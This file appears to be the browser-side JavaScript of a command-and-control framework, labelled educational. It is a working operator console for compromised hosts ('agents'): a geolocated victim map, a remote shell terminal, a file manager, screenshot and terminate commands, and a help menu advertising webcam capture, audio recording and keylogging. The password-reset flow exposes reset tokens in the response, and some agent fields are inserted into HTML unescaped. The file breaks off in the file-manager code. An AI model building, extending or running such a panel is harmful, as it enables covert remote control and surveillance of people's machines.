/**
 * C2 Framework - Main Application JavaScript
 * Educational Purpose Only
 */

// Global State
const state = {
    token: localStorage.getItem('c2_token'),
    user: JSON.parse(localStorage.getItem('c2_user') || 'null'),
    agents: [],
    selectedAgent: null,
    commandHistory: [],
    historyIndex: -1,
    currentPath: '/',
    currentPage: 'dashboard',
    socket: null
};

// API Configuration
const API_BASE = '/api';

// ========================
// API Client
// ========================
const api = {
    async request(endpoint, options = {}) {
        const url = `${API_BASE}${endpoint}`;
        const headers = {
            'Content-Type': 'application/json',
            ...options.headers
        };

        if (state.token) {
            headers['Authorization'] = `Bearer ${state.token}`;
        }

        try {
            const response = await fetch(url, {
                ...options,
                headers
            });

            let data;
            const contentType = response.headers.get('content-type');
            if (contentType && contentType.includes('application/json')) {
                data = await response.json();
            } else {
                data = { error: await response.text() || response.statusText };
            }

            if (!response.ok) {
                if (response.status === 401) {
                    logout();
                }
                throw new Error(data.error || 'Request failed');
            }

            return data;
        } catch (error) {
            console.error('API Error:', error);
            throw error;
        }
    },

    get(endpoint) {
        return this.request(endpoint);
    },

    post(endpoint, data) {
        return this.request(endpoint, {
            method: 'POST',
            body: JSON.stringify(data)
        });
    },

    delete(endpoint) {
        return this.request(endpoint, {
            method: 'DELETE'
        });
    }
};

// ========================
// Authentication
// ========================
async function login(username, password, rememberMe = false) {
    try {
        const data = await api.post('/auth/login', { username, password, remember_me: rememberMe });

        if (data.success) {
            state.token = data.token;
            state.user = data.user;
            localStorage.setItem('c2_token', data.token);
            localStorage.setItem('c2_user', JSON.stringify(data.user));

            showApp();
            showToast('Login successful', 'success');
            initializeApp();
        }
    } catch (error) {
        showLoginError(error.message);
    }
}

function logout() {
    // Best-effort server-side audit log. Do not block UI logout on network errors.
    const token = state.token;
    if (token) {
        fetch(`${API_BASE}/auth/logout`, {
            method: 'POST',
            headers: {
                'Content-Type': 'application/json',
                'Authorization': `Bearer ${token}`
            },
            body: JSON.stringify({})
        }).catch(() => { });
    }

    state.token = null;
    state.user = null;
    localStorage.removeItem('c2_token');
    localStorage.removeItem('c2_user');

    if (state.socket) {
        state.socket.disconnect();
    }

    hideApp();
    showToast('Logged out', 'info');
}

function showLoginError(message) {
    const errorDiv = document.getElementById('login-error');
    errorDiv.textContent = message;
    errorDiv.style.display = 'block';

    setTimeout(() => {
        errorDiv.style.display = 'none';
    }, 5000);
}

// Registration
async function register(username, email, password, role) {
    try {
        const data = await api.post('/auth/register', { username, email, password, role });

        if (data.success) {
            showRegisterSuccess('Account created! You can now login.');
            // Switch to login form after successful registration
            setTimeout(() => {
                toggleAuthMode('login');
            }, 2000);
        }
    } catch (error) {
        showRegisterError(error.message);
    }
}

function showRegisterError(message) {
    const errorDiv = document.getElementById('register-error');
    const successDiv = document.getElementById('register-success');

    successDiv.textContent = '';
    errorDiv.textContent = message;
    errorDiv.style.display = 'block';

    setTimeout(() => {
        errorDiv.style.display = 'none';
    }, 5000);
}

function showRegisterSuccess(message) {
    const errorDiv = document.getElementById('register-error');
    const successDiv = document.getElementById('register-success');

    errorDiv.textContent = '';
    successDiv.textContent = message;
    successDiv.style.display = 'block';
}

function toggleAuthMode(mode) {
    const loginForm = document.getElementById('login-form');
    const registerForm = document.getElementById('register-form');
    const forgotForm = document.getElementById('forgot-password-form');
    const resetForm = document.getElementById('reset-password-form');
    const loginBtn = document.getElementById('toggle-login');
    const registerBtn = document.getElementById('toggle-register');

    // Always hide forgot/reset forms when toggling
    forgotForm.classList.add('hidden');
    resetForm.classList.add('hidden');

    if (mode === 'login') {
        loginForm.classList.remove('hidden');
        registerForm.classList.add('hidden');
        loginBtn.classList.add('active');
        registerBtn.classList.remove('active');
    } else {
        loginForm.classList.add('hidden');
        registerForm.classList.remove('hidden');
        loginBtn.classList.remove('active');
        registerBtn.classList.add('active');
    }

    // Clear errors
    document.getElementById('login-error').textContent = '';
    document.getElementById('register-error').textContent = '';
    document.getElementById('register-success').textContent = '';
}

// Forgot Password Functions
function showForgotPasswordForm() {
    document.getElementById('login-form').classList.add('hidden');
    document.getElementById('register-form').classList.add('hidden');
    document.getElementById('forgot-password-form').classList.remove('hidden');
    document.getElementById('reset-password-form').classList.add('hidden');
    document.getElementById('toggle-login').classList.remove('active');
    document.getElementById('toggle-register').classList.remove('active');
    clearForgotPasswordMessages();
}

function showResetPasswordForm(token = '') {
    document.getElementById('login-form').classList.add('hidden');
    document.getElementById('register-form').classList.add('hidden');
    document.getElementById('forgot-password-form').classList.add('hidden');
    document.getElementById('reset-password-form').classList.remove('hidden');
    document.getElementById('toggle-login').classList.remove('active');
    document.getElementById('toggle-register').classList.remove('active');

    if (token) {
        document.getElementById('reset-token').value = token;
    }
    clearResetPasswordMessages();
}

function backToLogin() {
    document.getElementById('login-form').classList.remove('hidden');
    document.getElementById('register-form').classList.add('hidden');
    document.getElementById('forgot-password-form').classList.add('hidden');
    document.getElementById('reset-password-form').classList.add('hidden');
    document.getElementById('toggle-login').classList.add('active');
    document.getElementById('toggle-register').classList.remove('active');
}

function clearForgotPasswordMessages() {
    document.getElementById('forgot-error').textContent = '';
    document.getElementById('forgot-error').style.display = 'none';
    document.getElementById('forgot-success').textContent = '';
    document.getElementById('forgot-success').style.display = 'none';
}

function clearResetPasswordMessages() {
    document.getElementById('reset-error').textContent = '';
    document.getElementById('reset-error').style.display = 'none';
    document.getElementById('reset-success').textContent = '';
    document.getElementById('reset-success').style.display = 'none';
}

async function requestPasswordReset(emailOrUsername) {
    try {
        clearForgotPasswordMessages();
        const data = await api.post('/auth/forgot-password', { email: emailOrUsername });

        if (data.success) {
            const successDiv = document.getElementById('forgot-success');
            if (data.reset_token) {
                successDiv.innerHTML = `
                    <p>${data.message}</p>
                    <p><strong>Token:</strong> <code style="word-break: break-all;">${data.reset_token}</code></p>
                    <p><small>${data.note}</small></p>
                    <button type="button" class="btn btn-sm" onclick="showResetPasswordForm('${data.reset_token}')">
                        Use Token to Reset Password
                    </button>
                `;
            } else {
                successDiv.textContent = data.message;
            }
            successDiv.style.display = 'block';
        }
    } catch (error) {
        const errorDiv = document.getElementById('forgot-error');
        errorDiv.textContent = error.message;
        errorDiv.style.display = 'block';
    }
}

async function resetPassword(token, newPassword) {
    try {
        clearResetPasswordMessages();
        const data = await api.post('/auth/reset-password', { token, new_password: newPassword });

        if (data.success) {
            const successDiv = document.getElementById('reset-success');
            successDiv.textContent = data.message;
            successDiv.style.display = 'block';

            // Redirect to login after 2 seconds
            setTimeout(() => {
                backToLogin();
            }, 2000);
        }
    } catch (error) {
        const errorDiv = document.getElementById('reset-error');
        errorDiv.textContent = error.message;
        errorDiv.style.display = 'block';
    }
}

// ========================
// App Initialization
// ========================
function showApp() {
    document.getElementById('login-screen').classList.add('hidden');
    document.getElementById('app').classList.remove('hidden');
    document.getElementById('current-user').textContent = state.user?.username || 'User';

    // Show admin-only nav items
    const role = state.user?.role;
    if (role === 'admin' || role === 'teacher') {
        document.querySelectorAll('.admin-only').forEach(el => {
            el.style.display = '';
        });
    }

    // Request browser notification permission
    if ('Notification' in window && Notification.permission === 'default') {
        Notification.requestPermission();
    }
}

function hideApp() {
    document.getElementById('login-screen').classList.remove('hidden');
    document.getElementById('app').classList.add('hidden');
}

function initializeApp() {
    // Connect WebSocket
    connectWebSocket();

    // Load initial data
    refreshAgents();
    loadStats();
    loadLogs();
    initMap();

    // Set up auto-refresh
    setInterval(refreshAgents, 30000);
    setInterval(loadStats, 30000);
    setInterval(refreshMap, 60000);  // Refresh map every minute
}

// ========================
// World Map
// ========================
let worldMap = null;
let mapMarkers = [];

function initMap() {
    // Initialize Leaflet map with dark theme
    const mapContainer = document.getElementById('world-map');
    if (!mapContainer) {
        console.warn('Map container not found');
        return;
    }

    if (typeof L === 'undefined') {
        console.warn('Leaflet library not loaded');
        return;
    }

    try {
        worldMap = L.map('world-map', {
            center: [20, 0],
            zoom: 2,
            minZoom: 1,
            maxZoom: 10
        });

        // Use CartoDB dark tiles
        L.tileLayer('https://{s}.basemaps.cartocdn.com/dark_all/{z}/{x}/{y}{r}.png', {
            attribution: '&copy; <a href="https://www.openstreetmap.org/copyright">OSM</a> &copy; <a href="https://carto.com/attributions">CARTO</a>',
            subdomains: 'abcd',
            maxZoom: 19
        }).addTo(worldMap);

        console.log('Map initialized successfully');

        // Load agent locations (don't wait for this)
        refreshMap();
    } catch (error) {
        console.error('Failed to initialize map:', error);
    }
}

async function refreshMap() {
    if (!worldMap) {
        console.log('Map not initialized yet');
        return;
    }

    try {
        const data = await api.get('/agents/geo');

        // Clear existing markers
        mapMarkers.forEach(marker => worldMap.removeLayer(marker));
        mapMarkers = [];

        if (!data.locations || data.locations.length === 0) {
            console.log('No agent locations to display');
            return;
        }

        // Add markers for each agent
        data.locations.forEach(loc => {
            if (loc.lat === 0 && loc.lon === 0) return;

            // Custom marker color based on status
            const markerColor = loc.status === 'online' ? '#10b981' : '#ef4444';

            const icon = L.divIcon({
                className: 'custom-marker',
                html: `<div style="
                    background: ${markerColor};
                    width: 14px;
                    height: 14px;
                    border-radius: 50%;
                    border: 2px solid white;
                    box-shadow: 0 2px 8px rgba(0,0,0,0.5);
                "></div>`,
                iconSize: [14, 14],
                iconAnchor: [7, 7]
            });

            const marker = L.marker([loc.lat, loc.lon], { icon })
                .addTo(worldMap)
                .bindPopup(`
                    <h4>${escapeHtml(loc.hostname || 'Unknown')}</h4>
                    <p><strong>User:</strong> ${escapeHtml(loc.username || 'Unknown')}</p>
                    <p><strong>IP:</strong> ${loc.ip}</p>
                    <p><strong>OS:</strong> ${loc.os_type || 'Unknown'}</p>
                    <p><strong>Location:</strong> ${loc.city}, ${loc.country}</p>
                    <p><strong>Status:</strong> <span style="color: ${markerColor}">${loc.status}</span></p>
                `);

            mapMarkers.push(marker);
        });

    } catch (error) {
        console.error('Failed to load agent locations:', error);
    }
}

function toggleMap() {
    const mapContainer = document.getElementById('world-map');
    const toggleIcon = document.getElementById('map-toggle-icon');
    const toggleBtn = document.getElementById('map-toggle-btn');

    if (mapContainer.classList.contains('collapsed')) {
        // Expand
        mapContainer.classList.remove('collapsed');
        toggleIcon.classList.remove('fa-chevron-down');
        toggleIcon.classList.add('fa-chevron-up');
        toggleBtn.title = 'Collapse';

        // Invalidate map size after animation
        setTimeout(() => {
            if (worldMap) worldMap.invalidateSize();
        }, 300);
    } else {
        // Collapse
        mapContainer.classList.add('collapsed');
        toggleIcon.classList.remove('fa-chevron-up');
        toggleIcon.classList.add('fa-chevron-down');
        toggleBtn.title = 'Expand';
    }
}

// ========================
// WebSocket
// ========================
let _previousAgentIds = new Set();

function connectWebSocket() {
    if (typeof io === 'undefined') {
        console.warn('Socket.IO not loaded');
        return;
    }

    state.socket = io({
        transports: ['websocket', 'polling']
    });

    state.socket.on('connect', () => {
        console.log('WebSocket connected');
        state.socket.emit('subscribe_agents');
    });

    state.socket.on('agents_update', (data) => {
        const oldOnlineIds = new Set(
            state.agents.filter(a => a.status === 'online').map(a => a.agent_id)
        );
        state.agents = data.agents;
        updateAgentsUI();

        // Detect new online agents
        const nowOnline = state.agents.filter(a => a.status === 'online');
        nowOnline.forEach(agent => {
            if (!oldOnlineIds.has(agent.agent_id) && _previousAgentIds.size > 0) {
                notifyNewAgent(agent);
            }
        });
        _previousAgentIds = new Set(state.agents.map(a => a.agent_id));
    });

    state.socket.on('command_result', (data) => {
        handleCommandResult(data);
    });
}

function handleCommandResult(data) {
    console.log('Command result received:', data);

    // Remove typing indicator
    const typingEl = document.getElementById('terminal-typing-indicator');
    if (typingEl) typingEl.remove();
    try {
        const cmdObj = JSON.parse(data.command);
        if (cmdObj.type === 'screenshot') {
            if (data.status === 'completed' && data.result) {
                // Show screenshot in modal
                const imgContent = `<div style="text-align: center;">
                    <img src="data:image/png;base64,${data.result}" style="max-width: 100%; border: 1px solid #333; border-radius: 4px;">
                    <div style="margin-top: 10px;">
                        <a href="data:image/png;base64,${data.result}" download="screenshot_${Date.now()}.png" class="btn btn-primary">
                            <i class="fas fa-download"></i> Download
                        </a>
                    </div>
                </div>`;
                openModal('Screenshot Result', imgContent);
                showToast('Screenshot received', 'success');
            } else {
                showToast('Screenshot failed: ' + data.result, 'error');
            }
            return;
        }
    } catch (e) {
        // Not a JSON command, proceed as normal shell command
    }

    // Check if it's a file listing (triggered from file manager)
    if (state.currentPage === 'files' && state.selectedAgent === data.agent_id) {
        // Only update if the command was actually a file_list command
        let isFileList = false;
        try {
            const c = JSON.parse(data.command);
            if (c.type === 'file_list') isFileList = true;
        } catch (e) { }

        if (isFileList) {
            const fileList = document.getElementById('file-list');
            try {
                if (data.status === 'completed') {
                    try {
                        const files = JSON.parse(data.result);
                        if (Array.isArray(files)) {
                            updateFileList(files);
                            return;
                        }
                    } catch (err) {
                        fileList.innerHTML = `<pre>${escapeHtml(data.result)}</pre>`;
                    }
                } else {
                    fileList.innerHTML = `<p class="error">Error: ${data.result}</p>`;
                }
            } catch (e) {
                console.error('File list error:', e);
            }
        }
    }

    // Default: Terminal Output
    // Only show if we are on the terminal page OR if we're debugging
    // Append to terminal output regardless for normal commands
    // BUT SKIP internal JSON commands like file_list, screenshot, etc. if they are successfully handled above

    let isInternalCommand = false;
    try {
        const c = JSON.parse(data.command);
        if (c.type) isInternalCommand = true;
    } catch (e) { }

    if (!isInternalCommand) {
        const terminalOutput = document.getElementById('terminal-output');
        if (terminalOutput) {
            const entry = document.createElement('div');
            entry.className = 'terminal-entry';

            let outputClass = data.status === 'completed' ? 'success' : 'error';

            const agent = state.agents.find(a => a.agent_id === data.agent_id);
            const user = agent ? (agent.username || 'unknown') : 'unknown';
            const host = agent ? (agent.hostname || data.agent_id.substring(0, 8)) : data.agent_id.substring(0, 8);
            const sep = user === 'root' ? '#' : '$';

            entry.innerHTML = `
                <div class="cmd-line">
                    <span class="prompt">${escapeHtml(user)}@${escapeHtml(host)}:~${sep}</span> 
                    <span class="cmd">${escapeHtml(data.command)}</span>
                </div>
                <div class="cmd-result ${outputClass}">${escapeHtml(data.result)}</div>
            `;

            terminalOutput.appendChild(entry);
            terminalOutput.scrollTop = terminalOutput.scrollHeight;
        }
    }

    // Always show toast for background completions if not on relevant page
    // (Optional: filter out system commands here too if too noisy)
    if (state.currentPage !== 'terminal' && state.currentPage !== 'files' && !isInternalCommand) {
        showToast(`Command completed: ${data.command.substring(0, 20)}...`, 'info');
    }
}

// Note: Socket disconnect handler is attached in initializeApp() after socket is created

// ========================
// Navigation
// ========================
function setupNavigation() {
    document.querySelectorAll('.nav-item').forEach(item => {
        item.addEventListener('click', (e) => {
            e.preventDefault();
            const page = item.dataset.page;
            navigateTo(page);
        });
    });
}

function navigateTo(page) {
    // Track current page in state
    state.currentPage = page;

    // Update nav items
    document.querySelectorAll('.nav-item').forEach(item => {
        item.classList.toggle('active', item.dataset.page === page);
    });

    // Update pages — re-trigger animation
    document.querySelectorAll('.page').forEach(p => {
        const isTarget = p.id === `page-${page}`;
        p.classList.toggle('active', isTarget);
        if (isTarget) {
            p.style.animation = 'none';
            p.offsetHeight; // trigger reflow
            p.style.animation = '';
        }
    });

    // Page-specific actions
    if (page === 'agents') {
        refreshAgents();
    } else if (page === 'files') {
        updateFileAgents();
    } else if (page === 'terminal') {
        updateTerminalAgents();
    } else if (page === 'logs') {
        if (typeof fetchLogs === 'function') {
            fetchLogs();
        }
    } else if (page === 'settings') {
        loadSettings();
    } else if (page === 'users') {
        loadUsers();
    }
}

// ========================
// Agents
// ========================
async function refreshAgents() {
    try {
        const data = await api.get('/agents');
        state.agents = data.agents || [];
        updateAgentsUI();
    } catch (error) {
        console.error('Failed to load agents:', error);
    }
}

function updateAgentsUI() {
    // Update count badge
    const onlineCount = state.agents.filter(a => a.status === 'online').length;
    document.getElementById('agents-count').textContent = onlineCount;

    // Update stats
    document.getElementById('stat-online').textContent = onlineCount;
    document.getElementById('stat-total').textContent = state.agents.length;
    document.getElementById('stat-offline').textContent = state.agents.length - onlineCount;

    // Update dashboard table
    const tbody = document.getElementById('agents-tbody');
    tbody.innerHTML = state.agents.slice(0, 10).map(agent => `
        <tr>
            <td>
                <span class="status status-${agent.status}">${agent.status}</span>
            </td>
            <td>${escapeHtml(agent.hostname || 'Unknown')}</td>
            <td>${escapeHtml(agent.username || 'Unknown')}</td>
            <td>${escapeHtml(agent.os_type || 'Unknown')}</td>
            <td>${escapeHtml(agent.internal_ip || 'Unknown')}</td>
            <td>${formatTime(agent.last_seen)}</td>
            <td>
                <div class="action-btns">
                    <button class="action-btn" onclick="viewAgentDetails('${agent.agent_id}')" title="Details">
                        <i class="fas fa-info-circle"></i>
                    </button>
                    <button class="action-btn" onclick="openTerminal('${agent.agent_id}')" title="Terminal">
                        <i class="fas fa-terminal"></i>
                    </button>
                    <button class="action-btn" onclick="openFileManager('${agent.agent_id}')" title="Files">
                        <i class="fas fa-folder"></i>
                    </button>
                    <button class="action-btn danger" onclick="deleteAgent('${agent.agent_id}')" title="Delete">
                        <i class="fas fa-trash"></i>
                    </button>
                </div>
            </td>
        </tr>
    `).join('');

    // Update full agents table
    const fullTbody = document.getElementById('agents-full-tbody');
    fullTbody.innerHTML = state.agents.map(agent => `
        <tr>
            <td>
                <span class="status status-${agent.status}">${agent.status}</span>
            </td>
            <td title="${agent.agent_id}">${agent.agent_id?.substring(0, 8)}...</td>
            <td>${escapeHtml(agent.hostname || 'Unknown')}</td>
            <td>${escapeHtml(agent.username || 'Unknown')}</td>
            <td>${escapeHtml(agent.os_type || 'Unknown')}${agent.os_version ? ' ' + escapeHtml(agent.os_version) : ''}</td>
            <td>${escapeHtml(agent.architecture || 'Unknown')}</td>
            <td>${escapeHtml(agent.internal_ip || 'Unknown')}</td>
            <td>${escapeHtml(agent.external_ip || 'Unknown')}</td>
            <td>${formatTime(agent.first_seen)}</td>
            <td>${formatTime(agent.last_seen)}</td>
            <td>
                <div class="action-btns">
                    <button class="action-btn" onclick="viewAgentDetails('${agent.agent_id}')" title="Details">
                        <i class="fas fa-info-circle"></i>
                    </button>
                    <button class="action-btn" onclick="openTerminal('${agent.agent_id}')" title="Terminal">
                        <i class="fas fa-terminal"></i>
                    </button>
                    <button class="action-btn" onclick="openFileManager('${agent.agent_id}')" title="Files">
                        <i class="fas fa-folder"></i>
                    </button>
                    <button class="action-btn danger" onclick="deleteAgent('${agent.agent_id}')" title="Delete">
                        <i class="fas fa-trash"></i>
                    </button>
                </div>
            </td>
        </tr>
    `).join('');

    // Update terminal agents list
    updateTerminalAgents();
    updateFileAgents();
}

async function deleteAgent(agentId) {
    if (!confirm('Are you sure you want to delete this agent?')) {
        return;
    }

    try {
        await api.delete(`/agents/${agentId}`);
        showToast('Agent deleted', 'success');
        refreshAgents();
    } catch (error) {
        showToast(error.message, 'error');
    }
}

function viewAgentDetails(agentId) {
    openAgentModal(agentId);
}

// Current agent being viewed in modal
let currentModalAgent = null;

function openAgentModal(agentId) {
    const agent = state.agents.find(a => a.agent_id === agentId);
    if (!agent) return;

    currentModalAgent = agent;

    // Update modal header
    const statusEl = document.getElementById('agent-modal-status');
    statusEl.textContent = agent.status;
    statusEl.className = `status status-${agent.status}`;
    document.getElementById('agent-modal-title').textContent = agent.hostname || 'Unknown';

    // Populate Overview tab
    document.getElementById('info-agent-id').textContent = agent.agent_id;
    document.getElementById('info-hostname').textContent = agent.hostname || '-';
    document.getElementById('info-username').textContent = agent.username || '-';
    document.getElementById('info-os').textContent = `${agent.os_type || '-'} ${agent.os_version || ''}`.trim();
    document.getElementById('info-arch').textContent = agent.architecture || '-';
    document.getElementById('info-mac').textContent = agent.mac_address || '-';
    document.getElementById('info-internal-ip').textContent = agent.internal_ip || '-';
    document.getElementById('info-external-ip').textContent = agent.external_ip || '-';
    document.getElementById('info-first-seen').textContent = agent.first_seen ? new Date(agent.first_seen).toLocaleString() : '-';
    document.getElementById('info-last-seen').textContent = agent.last_seen ? new Date(agent.last_seen).toLocaleString() : '-';

    // Calculate uptime
    if (agent.first_seen) {
        const uptime = calculateUptime(agent.first_seen);
        document.getElementById('info-uptime').textContent = uptime;
    } else {
        document.getElementById('info-uptime').textContent = '-';
    }

    // Populate System tab from system_info JSON if available
    const sysInfo = agent.system_info || {};
    document.getElementById('info-cpu').textContent = sysInfo.cpu || '-';
    document.getElementById('info-ram').textContent = sysInfo.ram || '-';
    document.getElementById('info-disk').textContent = sysInfo.disk || '-';
    document.getElementById('info-gpu').textContent = sysInfo.gpu || '-';
    document.getElementById('info-screen').textContent = sysInfo.screen || '-';
    document.getElementById('info-antivirus').textContent = sysInfo.antivirus || '-';
    document.getElementById('info-firewall').textContent = sysInfo.firewall || '-';
    document.getElementById('info-uac').textContent = sysInfo.uac || '-';

    // Populate Network tab
    document.getElementById('info-dns').textContent = sysInfo.dns || '-';
    document.getElementById('info-proxy').textContent = sysInfo.proxy || 'None';

    // Reset to Overview tab
    switchAgentTab('overview');

    // Show modal
    document.getElementById('agent-modal').classList.add('active');
}

function closeAgentModal() {
    document.getElementById('agent-modal').classList.remove('active');
    currentModalAgent = null;
}

function switchAgentTab(tabName) {
    // Update tab buttons
    document.querySelectorAll('.agent-tab').forEach(tab => {
        tab.classList.toggle('active', tab.dataset.tab === tabName);
    });

    // Update tab content
    document.querySelectorAll('.agent-tab-content').forEach(content => {
        content.classList.toggle('active', content.id === `tab-${tabName}`);
    });
}

function calculateUptime(firstSeen) {
    const start = new Date(firstSeen);
    const now = new Date();
    const diff = now - start;

    const days = Math.floor(diff / (1000 * 60 * 60 * 24));
    const hours = Math.floor((diff % (1000 * 60 * 60 * 24)) / (1000 * 60 * 60));
    const minutes = Math.floor((diff % (1000 * 60 * 60)) / (1000 * 60));

    if (days > 0) {
        return `${days}d ${hours}h ${minutes}m`;
    } else if (hours > 0) {
        return `${hours}h ${minutes}m`;
    } else {
        return `${minutes}m`;
    }
}

// Agent modal action buttons
function openTerminalFromModal() {
    if (currentModalAgent) {
        closeAgentModal();
        openTerminal(currentModalAgent.agent_id);
    }
}

function openFilesFromModal() {
    if (currentModalAgent) {
        closeAgentModal();
        openFileManager(currentModalAgent.agent_id);
    }
}

async function takeScreenshot() {
    if (!currentModalAgent) return;

    try {
        showToast('Requesting screenshot...', 'info');
        await api.post(`/agents/${currentModalAgent.agent_id}/command`, {
            command: JSON.stringify({ type: 'screenshot' })
        });
        showToast('Screenshot command sent', 'success');
    } catch (error) {
        showToast(error.message, 'error');
    }
}

async function terminateSession() {
    if (!currentModalAgent) return;

    if (!confirm(`Are you sure you want to terminate the session for ${currentModalAgent.hostname}?`)) {
        return;
    }

    try {
        await api.post(`/agents/${currentModalAgent.agent_id}/command`, {
            command: JSON.stringify({ type: 'terminate' })
        });
        showToast('Terminate command sent', 'success');
        closeAgentModal();
    } catch (error) {
        showToast(error.message, 'error');
    }
}

function deleteAgentFromModal() {
    if (currentModalAgent) {
        closeAgentModal();
        deleteAgent(currentModalAgent.agent_id);
    }
}

// Initialize tab click handlers
document.addEventListener('DOMContentLoaded', function () {
    document.querySelectorAll('.agent-tab').forEach(tab => {
        tab.addEventListener('click', () => {
            switchAgentTab(tab.dataset.tab);
        });
    });
});

// ========================
// Terminal
// ========================
function updateTerminalAgents() {
    const container = document.getElementById('terminal-agents');

    if (state.agents.length === 0) {
        container.innerHTML = '<p class="no-agents">No agents connected</p>';
        return;
    }

    container.innerHTML = state.agents.map(agent => `
        <div class="agent-selector-item ${state.selectedAgent === agent.agent_id ? 'selected' : ''}"
             onclick="selectAgent('${agent.agent_id}')">
            <div class="hostname">
                <span class="status status-${agent.status}"></span>
                ${escapeHtml(agent.hostname || 'Unknown')}
            </div>
            <div class="details">${agent.os_type} | ${agent.internal_ip}</div>
        </div>
    `).join('');
}

function selectAgent(agentId) {
    state.selectedAgent = agentId;
    const agent = state.agents.find(a => a.agent_id === agentId);

    // Update UI
    updateTerminalAgents();
    document.getElementById('terminal-title').textContent =
        agent ? `${agent.hostname} (${agent.internal_ip})` : 'No Agent Selected';

    // Enable input
    const input = document.getElementById('terminal-input');
    const sendBtn = document.getElementById('send-cmd');
    input.disabled = !agentId;
    sendBtn.disabled = !agentId;

    if (agentId) {
        input.focus();
        clearTerminal();
        appendToTerminal('Connected to agent: ' + agent.hostname, 'success');
    }
}

function openTerminal(agentId) {
    navigateTo('terminal');
    selectAgent(agentId);
}

// Terminal State
const terminalState = {
    history: [],
    historyIndex: -1,
    currentInput: ''
};

// Help Menu Data
const HELP_MENU = `
<div class="help-section">
    <h4>System Information</h4>
    <div class="help-grid">
        <span class="cmd">systeminfo</span> <span>Full system information</span>
        <span class="cmd">tasklist</span> <span>Running processes (Windows)</span>
        <span class="cmd">netstat -ano</span> <span>Network connections</span>
        <span class="cmd">ipconfig /all</span> <span>IP configuration</span>
    </div>

    <h4>File Operations</h4>
    <div class="help-grid">
        <span class="cmd">ls / dir</span> <span>List files</span>
        <span class="cmd">cd [dir]</span> <span>Change directory</span>
        <span class="cmd">cat [file]</span> <span>View file content</span>
        <span class="cmd">download</span> <span>Download file</span>
        <span class="cmd">upload</span> <span>Upload file</span>
    </div>

    <h4>Security</h4>
    <div class="help-grid">
        <span class="cmd">ps aux</span> <span>Processes (Linux)</span>
        <span class="cmd">check-av</span> <span>Check antivirus status</span>
    </div>

    <h4>Surveillance</h4>
    <div class="help-grid">
        <span class="cmd">screenshot</span> <span>Capture screenshot</span>
        <span class="cmd">webcam-capture</span> <span>Capture webcam</span>
        <span class="cmd">audio-record</span> <span>Record audio</span>
        <span class="cmd">keylog-start</span> <span>Start keylogger</span>
    </div>
</div>
`;

async function sendCommand(command) {
    if (!state.selectedAgent || !command.trim()) return;

    const input = document.getElementById('terminal-input');

    // Handle Help Command
    if (command.trim().toLowerCase() === 'help') {
        const output = document.getElementById('terminal-output');
        const line = document.createElement('div');
        line.className = 'terminal-line output';
        line.innerHTML = HELP_MENU;
        output.appendChild(line);
        output.scrollTop = output.scrollHeight;

        // Add to history
        terminalState.history.push(command);
        terminalState.historyIndex = terminalState.history.length;
        input.value = '';
        return;
    }

    // Add to history
    terminalState.history.push(command);
    terminalState.historyIndex = terminalState.history.length;

    const agent = state.agents.find(a => a.agent_id === state.selectedAgent);
    const user = agent ? (agent.username || 'unknown') : 'unknown';
    const host = agent ? (agent.hostname || 'unknown') : 'unknown';
    const sep = user === 'root' ? '#' : '$';
    const prompt = `${user}@${host}:~${sep}`;

    const output = document.getElementById('terminal-output');
    const entry = document.createElement('div');
    entry.className = 'terminal-entry';
    entry.innerHTML = `
        <div class="cmd-line">
            <span class="prompt">${prompt}</span> 
            <span class="cmd">${escapeHtml(command)}</span>
        </div>
    `;
    output.appendChild(entry);

    // Show typing indicator
    const typing = document.createElement('div');
    typing.className = 'terminal-typing';
    typing.id = 'terminal-typing-indicator';
    typing.innerHTML = `Waiting for response <span class="dots"><span></span><span></span><span></span></span>`;
    output.appendChild(typing);
    output.scrollTop = output.scrollHeight;

    // Clear input
    input.value = '';

    try {
        const data = await api.post(`/agents/${state.selectedAgent}/command`, {
            command: command
        });

        // Typing indicator stays until socket delivers the result

    } catch (error) {
        // Remove typing indicator on error
        const ind = document.getElementById('terminal-typing-indicator');
        if (ind) ind.remove();
        entry.innerHTML += `<div class="cmd-result error terminal-line error">Error: ${escapeHtml(error.message)}</div>`;
    }
}

function appendToTerminal(text, type = 'output') {
    // Legacy function support
    const output = document.getElementById('terminal-output');
    const line = document.createElement('div');
    line.className = `terminal-line ${type}`;

    // Add copy button for output blocks
    if (type === 'output' || type === 'success' || type === 'error') {
        const id = 'out-' + Date.now();
        line.innerHTML = `
            <div class="output-content" id="${id}">${escapeHtml(text)}</div>
            <button class="copy-btn" onclick="copyToClipboard('${id}')" title="Copy Output">
                <i class="fas fa-copy"></i>
            </button>
        `;
    } else {
        line.textContent = text;
    }

    output.appendChild(line);
    output.scrollTop = output.scrollHeight;
}

function copyToClipboard(elementId) {
    const text = document.getElementById(elementId).innerText;
    navigator.clipboard.writeText(text).then(() => {
        showToast('Copied to clipboard', 'success');
    }).catch(err => {
        showToast('Failed to copy', 'error');
    });
}

function clearTerminal() {
    document.getElementById('terminal-output').innerHTML = '';
}

function exportTerminal() {
    const output = document.getElementById('terminal-output');
    const text = output.innerText;

    const blob = new Blob([text], { type: 'text/plain' });
    const url = URL.createObjectURL(blob);
    const a = document.createElement('a');
    a.href = url;
    a.download = `terminal_${new Date().toISOString().split('T')[0]}.txt`;
    a.click();
    URL.revokeObjectURL(url);
}

// Terminal Input Handlers
document.addEventListener('DOMContentLoaded', () => {
    const input = document.getElementById('terminal-input');

    if (input) {
        input.addEventListener('keydown', (e) => {
            if (e.key === 'ArrowUp') {
                e.preventDefault();
                if (terminalState.historyIndex > 0) {
                    terminalState.historyIndex--;
                    input.value = terminalState.history[terminalState.historyIndex];
                }
            } else if (e.key === 'ArrowDown') {
                e.preventDefault();
                if (terminalState.historyIndex < terminalState.history.length - 1) {
                    terminalState.historyIndex++;
                    input.value = terminalState.history[terminalState.historyIndex];
                } else {
                    terminalState.historyIndex = terminalState.history.length;
                    input.value = '';
                }
            } else if (e.key === 'Tab') {
                e.preventDefault();
                // Basic auto-complete
                const cmds = ['systeminfo', 'tasklist', 'netstat', 'ipconfig', 'ls', 'cd', 'dir', 'help'];
                const current = input.value.trim();
                const match = cmds.find(c => c.startsWith(current));
                if (match) input.value = match;
            } else if (e.key === 'Enter') {
                if (!e.shiftKey) {
                    e.preventDefault();
                    sendCommand(input.value);
                }
            }
        });
    }
});

// ========================
// File Manager
// ========================
function updateFileAgents() {
    const container = document.getElementById('file-agents');

    if (state.agents.length === 0) {
        container.innerHTML = '<p class="no-agents">No agents connected</p>';
        return;
    }

    container.innerHTML = state.agents.map(agent => `
        <div class="agent-selector-item"
             onclick="selectFileAgent('${agent.agent_id}')">
